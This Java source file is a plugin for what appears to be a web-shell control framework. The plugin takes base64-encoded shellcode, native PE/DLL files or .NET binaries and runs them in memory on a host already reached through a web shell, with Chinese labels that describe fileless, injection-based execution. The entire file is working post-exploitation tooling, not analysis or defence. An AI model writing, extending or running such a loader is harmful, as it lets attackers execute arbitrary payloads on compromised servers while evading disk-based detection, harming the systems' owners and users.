package core.web.plugin.impl;

import core.ApplicationContext;
import core.Encoding;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.web.plugin.WebPlugin;
import core.web.session.ShellSession;
import java.io.ByteArrayOutputStream;
import java.io.PrintStream;
import java.util.Arrays;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import shells.plugins.generic.PeLoader;
import shells.plugins.generic.ShellcodeLoader;

/**
 * Headless Shellcode & PE memory loader plugin (supports raw shellcode, PE -> shellcode via PeLoader, and .NET PE).
 */
public final class ShellcodeLoaderPlugin implements WebPlugin {

    @Override
    public String getId() {
        return "shellcode_loader";
    }

    @Override
    public String getName() {
        return "Shellcode / PE 内存加载器";
    }

    @Override
    public String getCategory() {
        return "execution";
    }

    @Override
    public String getDescription() {
        return "无落地执行 Shellcode 或将原生 PE/DLL 通过 PeLoader 转为 Shellcode 内存注入运行";
    }

    @Override
    public List<String> getSupportedPayloads() {
        return Arrays.asList("JavaDynamicPayload", "CSharpDynamicPayload", "NetCoreDynamicPayload");
    }

    @Override
    public List<Map<String, Object>> getSchemaFields() {
        return Arrays.asList(
                WebPlugin.field("mode", "加载类型", "select", "shellcode", true,
                        Arrays.asList("shellcode", "pe", "net_pe"), null, null),
                WebPlugin.field("binaryBase64", "Shellcode / PE 二进制 (Base64)", "file_base64", "",
                        true, null, "选择 .bin / .exe 文件", null),
                WebPlugin.field("commandLine", "宿主进程或命令行参数", "text", "",
                        false, null, "留空使用默认宿主进程或填写参数", null),
                WebPlugin.field("readWait", "读取回显超时 (ms)", "number", 15000, false, null, null, null)
        );
    }

    @Override
    public Map<String, Object> execute(ShellSession session, Map<String, Object> params) throws Exception {
        ShellEntity sh = session.ensureInitialized();
        Encoding enc = Encoding.getEncoding(sh);
        String mode = params.get("mode") == null ? "shellcode" : String.valueOf(params.get("mode"));
        String b64 = params.get("binaryBase64") == null ? "" : String.valueOf(params.get("binaryBase64")).trim();
        String cmd = params.get("commandLine") == null ? "" : String.valueOf(params.get("commandLine"));
        int waitMs = 15000;
        try {
            if (params.get("readWait") != null) {
                waitMs = Integer.parseInt(String.valueOf(params.get("readWait")));
            }
        } catch (Exception ignored) {}
        if (waitMs < 1000) waitMs = 1000;
        if (waitMs > 60000) waitMs = 60000;

        if (b64.isEmpty()) throw new IllegalArgumentException("binaryBase64 is required");
        byte[] rawBytes = Base64.getDecoder().decode(b64);

        ShellcodeLoader loader = findLoader(sh);
        loader.init(sh);

        byte[] res;
        if ("net_pe".equalsIgnoreCase(mode)) {
            res = loader.runNetPe2(cmd, rawBytes, waitMs);
        } else if ("pe".equalsIgnoreCase(mode)) {
            byte[] sc = PeLoader.peToShellcode(rawBytes, new PrintStream(new ByteArrayOutputStream()));
            if (sc == null || sc.length == 0) {
                throw new IllegalStateException("PeLoader failed to convert PE to shellcode");
            }
            res = loader.runShellcode(cmd, sc, waitMs);
        } else {
            res = loader.runShellcode(cmd, rawBytes, waitMs);
        }

        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("mode", mode);
        out.put("inputBytes", rawBytes.length);
        out.put("output", res == null ? "" : enc.Decoding(res));
        return out;
    }

    private static ShellcodeLoader findLoader(ShellEntity sh) {
        Plugin[] arr = ApplicationContext.getAllPlugin(sh.getPayload());
        if (arr != null) {
            for (Plugin p : arr) {
                if (p instanceof ShellcodeLoader) {
                    return (ShellcodeLoader) p;
                }
            }
        }
        throw new UnsupportedOperationException("No ShellcodeLoader plugin for " + sh.getPayload());
    }
}
